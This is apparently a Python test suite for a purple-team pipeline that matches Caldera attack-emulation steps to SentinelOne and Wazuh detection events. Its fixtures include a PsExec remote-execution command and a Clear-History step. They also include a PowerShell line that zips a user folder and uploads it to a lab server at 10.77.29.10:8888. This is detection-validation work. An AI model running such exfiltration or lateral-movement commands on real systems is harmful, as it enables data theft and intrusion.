"""Checks that time overlap alone cannot become an S1 detection claim."""

import csv
import json
import tempfile
import unittest
from datetime import datetime, timezone
from unittest.mock import patch
from pathlib import Path

import collection.collect_s1 as collect_s1
from collection.correlate_s1 import (S1_COLUMNS, command_correspondence, correlate,
                                    mark_s1_not_collected, merge_run_csv, words, write_results)


class CorrelationTests(unittest.TestCase):
    def setUp(self):
        self.report = {
            "host_group": [{"paw": "agent-a", "host": "SCRANTON"}],
            "steps": {"agent-a": {"steps": [
                {"link_id": "one", "ability_id": "ability-psexec", "name": "Remote launch",
                 "command": "& 'C:\\Tools\\PsExec64.exe' -p example-secret \\\\NASHUA -c python.exe",
                 "pid": 9220, "delegated": "2026-12-12T18:47:00Z", "run": "2026-12-12T18:48:00Z"},
                {"link_id": "two", "ability_id": "ability-clear", "name": "Clear history",
                 "command": "Clear-History", "pid": 1234,
                 "delegated": "2026-12-12T18:47:00Z", "run": "2026-12-12T18:48:00Z"},
            ]}},
        }
        self.explore = {
            "windows_host": "SCRANTON", "collection_status": "success", "window_finalized": True,
            "window_start": "2026-12-12T18:46:30Z", "window_end": "2026-12-12T18:49:30Z",
            "events": [], "event_count": 0,
        }

    def test_indicator_follows_matched_process_without_leaking_password(self):
        self.explore["events"] = [
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:30Z",
             "event": {"id": "process", "processName": "PsExec64.exe", "pid": 9220,
                       "eventType": "Process Creation", "processUniqueKey": "proc-a",
                       "processCmd": "-p example-secret \\\\NASHUA"}},
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:31Z",
             "event": {"id": "indicator", "processUniqueKey": "proc-a",
                       "eventType": "Behavioral Indicators",
                       "indicatorName": "Remote Execution"}},
        ]
        self.explore["event_count"] = 2
        result = correlate(self.report, [], self.explore)
        first, second = result["results"]
        self.assertEqual(first["s1_assessment"], "s1_specific_indicator_observed")
        self.assertEqual(first["s1_outcome"], "generic_detection")
        self.assertEqual(first["matched_indicators"], ["Remote Execution"])
        self.assertEqual(second["s1_assessment"], "no_matched_explore_evidence")
        self.assertEqual(second["s1_outcome"], "not_assessable")
        self.assertNotIn("example-secret", str(result))

    def test_matching_command_is_process_evidence_without_indicator(self):
        self.report["steps"]["agent-a"]["steps"][0].update({
            "command": "Compress-Archive -Path C:\\Users\\Public\\Supplies -DestinationPath C:\\Users\\Public\\supplies.zip -Force; Import-Module .\\upload.ps1; Upload-File -Uri http://10.77.29.10:8888/file/upload",
            "pid": 10872,
        })
        self.explore["events"] = [{
            "threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:30Z",
            "event": {"id": "process-upload", "eventType": "Process Creation",
                      "processName": "powershell.exe", "pid": 10872,
                      "processUniqueKey": "process-upload",
                      "processCmd": "-ExecutionPolicy Bypass -C \"Compress-Archive -Path C:\\Users\\Public\\Supplies -DestinationPath C:\\Users\\Public\\supplies.zip -Force; Import-Module .\\upload.ps1; Upload-File -Uri http://10.77.29.10:8888/file/upload\""},
        }]
        self.explore["event_count"] = 1
        first, second = correlate(self.report, [], self.explore)["results"]
        self.assertEqual(first["s1_assessment"], "s1_process_observed")
        self.assertEqual(first["s1_outcome"], "telemetry_only")
        self.assertEqual(first["command_evidence_status"], "matched")
        self.assertEqual(first["matched_command_process_event_ids"], ["process-upload"])
        self.assertTrue(first["matched_events"][0]["caldera_command_comparison"]["pid_matches"])
        self.assertEqual(second["command_evidence_status"], "no_match_in_explore")

    def test_truncated_command_matches_on_pid_and_distinctive_terms(self):
        command = "Compress-Archive -Path C:\\Users\\Public\\Supplies -DestinationPath C:\\Users\\Public\\supplies.zip -Force; Import-Module upload.ps1; Upload-File -Uri http://10.77.29.10:8888/file/upload; " + "Write-Output extra_data; " * 80
        step = {"pid": "10872", "_command": command, "_words": words(command)}
        event = {"eventType": "Process Creation", "pid": 10872,
                 "processCmd": "Compress-Archive -Path C:\\Users\\Public\\Supplies -DestinationPath C:\\Users\\Public\\supplies.zip -Force; Import-Module upload.ps1; Upload-File -Uri http://10.77.29.10:8888/file/upload"}
        comparison = command_correspondence(step, event, "pid")
        self.assertTrue(comparison["matched"])
        self.assertLess(comparison["similarity"], 0.75)

    def test_time_only_indicator_is_ambiguous(self):
        self.explore["events"] = [
            {"matched_time_utc": "2026-12-12T18:47:30Z",
             "event": {"eventType": "Indicator", "indicatorDescription": "Suspicious"}}
        ]
        self.explore["event_count"] = 1
        result = correlate(self.report, [], self.explore)
        self.assertTrue(all(row["s1_assessment"] == "ambiguous" for row in result["results"]))

    def test_generic_memory_indicator_is_not_a_detection(self):
        self.explore["events"] = [
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:30Z",
             "event": {"eventType": "Behavioral Indicators", "indicatorName": "Remote Memory Allocation",
                       "processName": "PsExec64.exe", "pid": 9220, "processUniqueKey": "proc-a"}}
        ]
        self.explore["event_count"] = 1
        result = correlate(self.report, [], self.explore)
        self.assertEqual(result["results"][0]["s1_assessment"], "s1_generic_indicator_only")
        self.assertEqual(result["results"][0]["s1_outcome"], "telemetry_only")

    def test_specific_indicator_links_via_responsible_parent_process(self):
        self.explore["events"] = [
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:30Z",
             "event": {"eventType": "Process Creation", "processName": "PsExec64.exe",
                       "pid": 9220, "processUniqueKey": "proc-a"}},
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:31Z",
             "event": {"eventType": "Behavioral Indicators", "indicatorName": "Service Create",
                       "indicatorDescription": "lab-service", "processUniqueKey": "target-a",
                       "parentProcessUniqueKey": "proc-a", "pid": 0}},
        ]
        self.explore["event_count"] = 2
        result = correlate(self.report, [], self.explore)
        self.assertEqual(result["results"][0]["s1_assessment"], "s1_specific_indicator_observed")
        self.assertEqual(result["results"][0]["matched_specific_indicators"], ["Service Create"])

    def tagged_step(self, tested="T1055.003", indicator="Process Injection", description=None, threats=(), **fields):
        """The first step's S1 result when one indicator is linked to its process."""
        self.report["steps"]["agent-a"]["steps"][0]["attack"] = {"technique_id": tested}
        self.explore["events"] = [
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:30Z",
             "event": {"id": "process", "eventType": "Process Creation", "processName": "PsExec64.exe",
                       "pid": 9220, "processUniqueKey": "proc-a"}},
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:31Z",
             "event": {"id": "indicator", "eventType": "Behavioral Indicators", "processUniqueKey": "proc-a",
                       "indicatorName": indicator, "indicatorDescription": description, **fields}},
        ]
        self.explore["event_count"] = 2
        return correlate(self.report, [], self.explore, threats)["results"][0]

    @staticmethod
    def threat(description="Process Injection", threat_id="threat-a", **technique):
        return {"id": threat_id, "indicators": [{"description": description, "tactics": [
            {"name": "Defense Evasion", "source": "MITRE", "techniques": [technique]}]}]}

    def test_named_technique_is_specific_by_the_same_rule_as_wazuh(self):
        for tested, match, outcome in (("T1055.003", "exact", "specific_detection"),
                                       ("T1055", "related", "specific_detection"),
                                       ("T1055.012", "different", "generic_detection"),
                                       ("T1003", "different", "generic_detection"),
                                       (None, "different", "generic_detection")):
            with self.subTest(tested=tested):
                row = self.tagged_step(tested, threats=[self.threat(name="T1055.003: Thread Hijacking")])
                self.assertEqual((row["technique_match"], row["s1_outcome"]), (match, outcome))
                self.assertEqual(row["indicator_techniques"], ["T1055.003"])
                self.assertEqual(row["technique_indicator_event_ids"],
                                 ["indicator"] if outcome == "specific_detection" else [])
        row = self.tagged_step("T1055", threats=[self.threat(name="T1055.003")])
        self.assertEqual(row["s1_assessment"], "s1_technique_indicator_observed")

    def test_technique_is_read_from_the_link_or_the_events_own_tag(self):
        link = "https://attack.mitre.org/techniques/T1055/003/"
        self.assertEqual(self.tagged_step(threats=[self.threat(name="Thread Hijacking", link=link)])["technique_match"], "exact")
        tagged = "A thread was hijacked. MITRE: Defense Evasion {T1055.003}"
        self.assertEqual(self.tagged_step(description=tagged)["technique_match"], "exact")
        # the threat record can carry the description where the event has a short name
        named = self.threat("A thread was  hijacked", name="T1055.003")
        self.assertEqual(self.tagged_step(description="a thread was hijacked.", threats=[named])["technique_match"], "exact")

    def test_technique_on_the_threat_alone_never_scores_a_step(self):
        for threats in ([self.threat("Another indicator", name="T1055.003")],     # not the linked indicator
                        [self.threat(threat_id="threat-b", name="T1055.003")],    # another threat's indicator
                        [self.threat("", name="T1055.003")]):                     # no wording to compare
            with self.subTest(threats=threats):
                row = self.tagged_step(threats=threats)
                self.assertEqual((row["s1_assessment"], row["indicator_techniques"], row["technique_match"]),
                                 ("s1_specific_indicator_observed", [], "none"))

    def test_other_steps_get_nothing_from_a_tagged_indicator(self):
        self.report["steps"]["agent-a"]["steps"][1]["attack"] = {"technique_id": "T1055.003"}
        self.tagged_step(threats=[self.threat(name="T1055.003")])
        second = correlate(self.report, [], self.explore, [self.threat(name="T1055.003")])["results"][1]
        self.assertEqual((second["s1_outcome"], second["indicator_techniques"]), ("not_assessable", []))

    def test_generic_memory_indicator_stays_generic_even_when_tagged(self):
        name = "Remote Memory Allocation"
        row = self.tagged_step(indicator=name, threats=[self.threat(name, name="T1055.003")])
        self.assertEqual((row["s1_outcome"], row["technique_match"]), ("telemetry_only", "none"))

    def test_technique_id_in_a_name_the_step_chose_is_not_a_tag(self):
        for description in ("T1055.003", "service {T1055.003}", "Task T1055.003 created"):
            row = self.tagged_step(indicator="Service Create", description=description)
            self.assertEqual(row["indicator_techniques"], [])

    def test_unexpected_threat_record_keeps_the_step_generic(self):
        odd = [{"id": "threat-a"}, {"id": "threat-a", "indicators": None}, {"id": "threat-a", "indicators": ["text"]},
               {"id": "threat-a", "indicators": [{"description": "Process Injection", "tactics": "T1055.003"}]},
               {"id": "threat-a", "indicators": [{"description": None, "tactics": [{"techniques": ["T1055.003", {"name": None}]}]}]}]
        for threat in odd:
            with self.subTest(threat=threat):
                self.assertEqual(self.tagged_step(threats=[threat])["s1_assessment"], "s1_specific_indicator_observed")

    def test_saved_threats_from_both_lists_are_used(self):
        self.tagged_step()
        with tempfile.TemporaryDirectory() as folder:
            run = Path(folder)
            for name, content in (("caldera-report.json", self.report), ("s1-explore-events.json", self.explore)):
                (run / name).write_text(json.dumps(content), encoding="utf-8")
            for key in ("threats", "threats_outside_window"):
                (run / "s1-threats.json").write_text(json.dumps({
                    "threat_count": 0, "threats": [], key: [self.threat(name="T1055.003")]}), encoding="utf-8")
                write_results(run)
                saved = json.loads((run / "s1-ability-correlation.json").read_text(encoding="utf-8"))
                self.assertEqual(saved["results"][0]["s1_outcome"], "specific_detection")
            with (run / "s1-ability-correlation.csv").open(newline="", encoding="utf-8-sig") as handle:
                row = next(csv.DictReader(handle))
            self.assertEqual((row["indicator_techniques"], row["technique_match"]), ("T1055.003", "exact"))

    def test_empty_or_partial_explore_is_not_assessable(self):
        result = correlate(self.report, [], self.explore)
        self.assertTrue(all(row["s1_assessment"] == "not_assessable" for row in result["results"]))
        self.assertTrue(all(row["command_evidence_status"] == "not_assessable" for row in result["results"]))
        self.explore["collection_status"] = "partial"
        result = correlate(self.report, [], self.explore)
        self.assertTrue(all(row["s1_assessment"] == "not_assessable" for row in result["results"]))

    def test_indicator_follows_grandchild_process(self):
        self.explore["events"] = [
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:10Z",
             "event": {"id": "root", "eventType": "Process Creation", "processName": "PsExec64.exe",
                       "pid": 9220, "processUniqueKey": "root"}},
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:11Z",
             "event": {"id": "child", "eventType": "Process Creation", "processName": "cmd.exe",
                       "processUniqueKey": "child", "parentProcessUniqueKey": "root"}},
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:12Z",
             "event": {"id": "grandchild", "eventType": "Process Creation", "processName": "sc.exe",
                       "processUniqueKey": "grandchild", "parentProcessUniqueKey": "child"}},
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:13Z",
             "event": {"id": "indicator", "eventType": "Behavioral Indicators",
                       "indicatorName": "Service Create", "processUniqueKey": "grandchild"}},
        ]
        rows = correlate(self.report, [], self.explore)["results"]
        self.assertEqual(rows[0]["matched_specific_indicators"], ["Service Create"])
        self.assertIn("descendant_process", {e["match_basis"] for e in rows[0]["matched_events"]})
        self.assertEqual(rows[1]["s1_assessment"], "no_matched_explore_evidence")

    def test_matched_file_event_does_not_claim_agent_process_tree(self):
        self.explore["events"] = [
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:10Z",
             "event": {"id": "file", "eventType": "File Creation",
                       "fileFullName": "C:\\Tools\\PsExec64.exe", "processUniqueKey": "sandcat"}},
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:11Z",
             "event": {"id": "indicator", "eventType": "Behavioral Indicators",
                       "indicatorName": "Unrelated Agent Behavior", "processUniqueKey": "sandcat"}},
        ]
        first = correlate(self.report, [], self.explore)["results"][0]
        self.assertEqual(first["s1_assessment"], "s1_process_observed")
        self.assertEqual(first["matched_specific_indicators"], [])

    def test_another_ability_root_blocks_descendant_claim(self):
        self.explore["events"] = [
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:10Z",
             "event": {"id": "root-a", "eventType": "Process Creation", "processName": "PsExec64.exe",
                       "pid": 9220, "processUniqueKey": "root-a"}},
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:11Z",
             "event": {"id": "root-b", "eventType": "Process Creation", "processName": "powershell.exe",
                       "pid": 1234, "processUniqueKey": "root-b", "parentProcessUniqueKey": "root-a"}},
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:12Z",
             "event": {"id": "indicator", "eventType": "Behavioral Indicators",
                       "indicatorName": "History Cleared", "processUniqueKey": "root-b"}},
        ]
        first, second = correlate(self.report, [], self.explore)["results"]
        self.assertEqual(first["matched_specific_indicators"], [])
        self.assertEqual(second["matched_specific_indicators"], ["History Cleared"])

    def test_late_descendant_does_not_inherit_finished_ability(self):
        self.explore["events"] = [
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:47:55Z",
             "event": {"id": "root", "eventType": "Process Creation", "pid": 9220,
                       "processUniqueKey": "root"}},
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:48:04Z",
             "event": {"id": "settling", "eventType": "File Creation",
                       "processUniqueKey": "root"}},
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:48:46Z",
             "event": {"id": "later-process", "eventType": "Process Creation",
                       "processUniqueKey": "later", "parentProcessUniqueKey": "root"}},
            {"threat_id": "threat-a", "matched_time_utc": "2026-12-12T18:48:47Z",
             "event": {"id": "later-indicator", "eventType": "Behavioral Indicators",
                       "indicatorName": "Service Create", "processUniqueKey": "later",
                       "parentProcessUniqueKey": "root"}},
        ]
        first = correlate(self.report, [], self.explore)["results"][0]
        ids = {event["event_id"] for event in first["matched_events"]}
        self.assertIn("root", ids)
        self.assertIn("settling", ids)
        self.assertNotIn("later-process", ids)
        self.assertNotIn("later-indicator", ids)
        self.assertEqual(first["matched_specific_indicators"], [])

    def test_routine_time_overlap_is_not_ambiguous(self):
        self.explore["events"] = [
            {"matched_time_utc": "2026-12-12T18:47:30Z",
             "event": {"eventType": "Network Action", "processName": "unrelated.exe"}}
        ]
        rows = correlate(self.report, [], self.explore)["results"]
        self.assertTrue(all(row["s1_assessment"] == "no_matched_explore_evidence" for row in rows))

    def test_rebuild_preserves_previous_files_and_writes_evidence_columns(self):
        with tempfile.TemporaryDirectory() as directory:
            run_dir = Path(directory)
            (run_dir / "caldera-report.json").write_text(json.dumps(self.report), encoding="utf-8")
            (run_dir / "s1-explore-events.json").write_text(json.dumps(self.explore), encoding="utf-8")
            (run_dir / "s1-ability-correlation.json").write_text("previous JSON", encoding="utf-8")
            (run_dir / "s1-ability-correlation.csv").write_text("previous CSV", encoding="utf-8")
            write_results(run_dir)
            self.assertEqual((run_dir / "s1-ability-correlation.before-process-tree.json").read_text(),
                             "previous JSON")
            self.assertEqual((run_dir / "s1-ability-correlation.before-process-tree.csv").read_text(),
                             "previous CSV")
            self.assertIn("matched_descendant_event_count",
                          (run_dir / "s1-ability-correlation.csv").read_text(encoding="utf-8-sig"))

    def test_correlation_records_no_story_scope_and_current_agent_observation(self):
        with tempfile.TemporaryDirectory() as directory:
            run_dir = Path(directory)
            explore = dict(self.explore, threat_ids_scanned=[],
                           coverage_status="no_known_threat_stories")
            (run_dir / "caldera-report.json").write_text(json.dumps(self.report), encoding="utf-8")
            (run_dir / "s1-explore-events.json").write_text(json.dumps(explore), encoding="utf-8")
            (run_dir / "s1-agent-status.json").write_text(json.dumps({
                "observation": "found", "collected_at": "2026-12-12T19:30:00Z"}), encoding="utf-8")
            output = write_results(run_dir)
            self.assertEqual(output["s1_explore_coverage_status"], "no_known_threat_stories")
            self.assertEqual(output["s1_agent_observation_at_collection"], "found")
            self.assertTrue(all(row["s1_assessment"] == "not_assessable"
                                for row in output["results"]))
            self.assertIn("s1_explore_coverage_status",
                          (run_dir / "s1-ability-correlation.csv").read_text(encoding="utf-8-sig"))


class MergeResultsTests(unittest.TestCase):
    def setUp(self):
        self.temporary = tempfile.TemporaryDirectory()
        self.addCleanup(self.temporary.cleanup)
        self.run = Path(self.temporary.name)
        (self.run / "results").mkdir()
        (self.run / "run-metadata.json").write_text(json.dumps({
            "operation_id": "op-1", "windows_host": "NASHUA"}), encoding="utf-8")
        self.csv_path = self.run / "results" / "results.csv"
        self.original = "link_id,host,outcome\none,NASHUA,detected_labelled\ntwo,NASHUA,telemetry_only\n"
        self.csv_path.write_text(self.original, encoding="utf-8")
        self.correlation = {
            "operation_id": "op-1", "windows_host": "NASHUA",
            "s1_explore_collection_status": "success",
            "s1_explore_coverage_status": "no_known_threat_stories",
            "s1_agent_observation_at_collection": "found",
            "new_threat_count": 0, "window_finalized": True,
            "results": [
                {"link_id": "two", "s1_assessment": "not_assessable",
                 "matched_event_count": 0, "matched_indicator_count": 0},
                {"link_id": "one", "s1_assessment": "s1_specific_indicator_observed",
                 "matched_event_count": 2, "matched_indicator_count": 1,
                 "command_evidence_status": "matched",
                 "matched_command_process_count": 1,
                 "matched_command_process_event_ids": ["process-1"],
                 "best_command_similarity": 0.94,
                 "matched_specific_indicators": ["Service Create"],
                 "matched_specific_indicator_event_ids": ["indicator-1"],
                 "indicator_techniques": ["T1055.003"], "technique_match": "different",
                 "matched_events": [{"event_id": "process-1"}, {"event_id": "indicator-1"}]},
            ],
        }

    def rows(self):
        with self.csv_path.open(newline="", encoding="utf-8-sig") as handle:
            reader = csv.DictReader(handle)
            return reader.fieldnames, list(reader)

    def test_combined_run_keeps_results_csv_without_duplicate_s1_csv(self):
        (self.run / "caldera-report.json").write_text("{}", encoding="utf-8")
        (self.run / "s1-explore-events.json").write_text(
            json.dumps({"threat_ids_scanned": []}), encoding="utf-8")
        duplicate = self.run / "s1-ability-correlation.csv"
        duplicate.write_text("old duplicate", encoding="utf-8")
        with patch("collection.correlate_s1.correlate", return_value=self.correlation):
            write_results(self.run)
        self.assertTrue(self.csv_path.is_file())
        self.assertTrue((self.run / "s1-ability-correlation.json").is_file())
        self.assertFalse(duplicate.exists())
        self.assertEqual(self.rows()[1][0]["s1_outcome"], "generic_detection")

    def test_join_is_by_link_id_and_refresh_is_idempotent(self):
        merge_run_csv(self.run, self.correlation)
        header, rows = self.rows()
        self.assertEqual(header[header.index("wazuh_outcome") + 1], "s1_outcome")
        self.assertEqual(rows[0]["outcome"], "detected_labelled")
        self.assertEqual(rows[0]["wazuh_outcome"], "specific_detection")
        self.assertEqual(rows[0]["s1_outcome"], "generic_detection")
        self.assertEqual(rows[0]["s1_assessment"], "s1_specific_indicator_observed")
        self.assertEqual(rows[0]["s1_evidence_event_ids"], "process-1; indicator-1")
        self.assertEqual(rows[0]["s1_command_evidence_status"], "matched")
        self.assertEqual(rows[0]["s1_matched_command_process_event_ids"], "process-1")
        self.assertEqual(rows[0]["s1_best_command_similarity"], "0.94")
        self.assertEqual((rows[0]["s1_indicator_techniques"], rows[0]["s1_technique_match"]), ("T1055.003", "different"))
        self.assertEqual(rows[1]["s1_assessment"], "not_assessable")
        self.assertEqual(rows[1]["wazuh_outcome"], "telemetry_only")
        self.assertEqual(rows[1]["s1_outcome"], "not_assessable")
        self.assertEqual(rows[1]["s1_explore_coverage_status"], "no_known_threat_stories")
        self.assertFalse((self.run / "results" / "results.wazuh-only.csv").exists())
        self.correlation["results"][1]["s1_assessment"] = "s1_process_observed"
        merge_run_csv(self.run, self.correlation)
        header, rows = self.rows()
        self.assertEqual(rows[0]["s1_assessment"], "s1_process_observed")
        self.assertEqual(rows[0]["s1_outcome"], "telemetry_only")
        self.assertEqual(sum(field == "s1_assessment" for field in header), 1)
        self.assertEqual(sum(field == "s1_outcome" for field in header), 1)
        self.assertTrue(all(field in header for field in S1_COLUMNS))

    def test_mismatched_links_do_not_touch_existing_csv(self):
        self.correlation["results"][0]["link_id"] = "another"
        with self.assertRaisesRegex(ValueError, "link IDs differ"):
            merge_run_csv(self.run, self.correlation)
        self.assertEqual(self.csv_path.read_text(), self.original)
        self.assertFalse((self.run / "results" / "results.wazuh-only.csv").exists())

    def test_offline_s1_is_explicit_and_can_later_be_replaced(self):
        mark_s1_not_collected(self.run, "skipped_unreachable")
        _, rows = self.rows()
        self.assertTrue(all(row["s1_assessment"] == "not_collected" for row in rows))
        self.assertTrue(all(row["s1_outcome"] == "not_assessable" for row in rows))
        self.assertTrue(all(row["s1_command_evidence_status"] == "not_collected" for row in rows))
        self.assertTrue(all(row["s1_explore_collection_status"] == "skipped_unreachable"
                            for row in rows))
        merge_run_csv(self.run, self.correlation)
        _, rows = self.rows()
        self.assertEqual(rows[0]["s1_assessment"], "s1_specific_indicator_observed")

class S1CollectionTests(unittest.TestCase):
    def setUp(self):
        self.temporary = tempfile.TemporaryDirectory()
        self.addCleanup(self.temporary.cleanup)
        self.folder = Path(self.temporary.name)
        self.start = datetime(2026, 12, 13, 11, 57, tzinfo=timezone.utc)
        self.end = datetime(2026, 12, 13, 12, 5, tzinfo=timezone.utc)

    def fake_pages(self, base, token, params, path="/web/api/v2.1/threats"):
        if path == "/web/api/v2.1/agents":
            return iter([[{"id": "agent-nashua", "computerName": "NASHUA",
                           "isActive": True, "infected": False,
                           "lastActiveDate": "2026-12-13T12:46:00Z"}]])
        return iter([[]])

    def test_no_threat_story_is_explicit_and_agent_snapshot_is_separate(self):
        with patch.object(collect_s1, "get_pages", side_effect=self.fake_pages):
            collect_s1.collect_window(self.folder, "https://s1.test", "fake-token",
                                      "NASHUA", self.start, self.end, operation_id="operation-3")
        explore = json.loads((self.folder / "s1-explore-events.json").read_text())
        agent = json.loads((self.folder / "s1-agent-status.json").read_text())
        self.assertEqual(explore["collection_status"], "success")
        self.assertEqual(explore["coverage_status"], "no_known_threat_stories")
        self.assertEqual(explore["event_count"], 0)
        self.assertEqual(agent["observation"], "found")
        self.assertEqual(agent["agents"][0]["isActive"], True)
        self.assertIn("not agent state throughout", agent["limitations"][0])

    def test_older_threat_keeps_its_classification_and_confidence(self):
        threat = {"id": "77", "agentRealtimeInfo": {"agentComputerName": "NASHUA"},
                  "threatInfo": {"createdAt": "2026-12-12T09:00:00Z", "threatName": "agent.exe",
                                 "classification": "Malware", "confidenceLevel": "malicious"}}

        def pages(base, token, params, path="/web/api/v2.1/threats"):
            old_threat = path == "/web/api/v2.1/threats" and "createdAt__gte" not in params
            return iter([[threat] if old_threat else []])

        with patch.object(collect_s1, "get_pages", side_effect=pages):
            collect_s1.collect_window(self.folder, "https://s1.test", "fake-token",
                                      "NASHUA", self.start, self.end, operation_id="operation-3")
        threats = json.loads((self.folder / "s1-threats.json").read_text())
        self.assertEqual((threats["threat_count"], threats["threats"]), (0, []))
        self.assertEqual(threats["threats_outside_window"], [threat])   # the full record, with S1's techniques
        saved = json.loads((self.folder / "s1-threat-events.json").read_text())["threats_scanned"][0]
        self.assertEqual((saved["id"], saved["name"], saved["classification"], saved["confidence"]),
                         ("77", "agent.exe", "Malware", "malicious"))

    def test_agent_api_error_does_not_discard_threat_export(self):
        def pages(base, token, params, path="/web/api/v2.1/threats"):
            if path == "/web/api/v2.1/agents":
                raise ValueError("HTTP 403")
            return iter([[]])

        with patch.object(collect_s1, "get_pages", side_effect=pages):
            collect_s1.collect_window(self.folder, "https://s1.test", "fake-token",
                                      "NASHUA", self.start, self.end, operation_id="operation-3")
        threats = json.loads((self.folder / "s1-threats.json").read_text())
        agent = json.loads((self.folder / "s1-agent-status.json").read_text())
        self.assertEqual(threats["collection_status"], "success")
        self.assertEqual(agent["collection_status"], "error")
        self.assertEqual(agent["observation"], "unavailable")

if __name__ == "__main__":
    unittest.main()
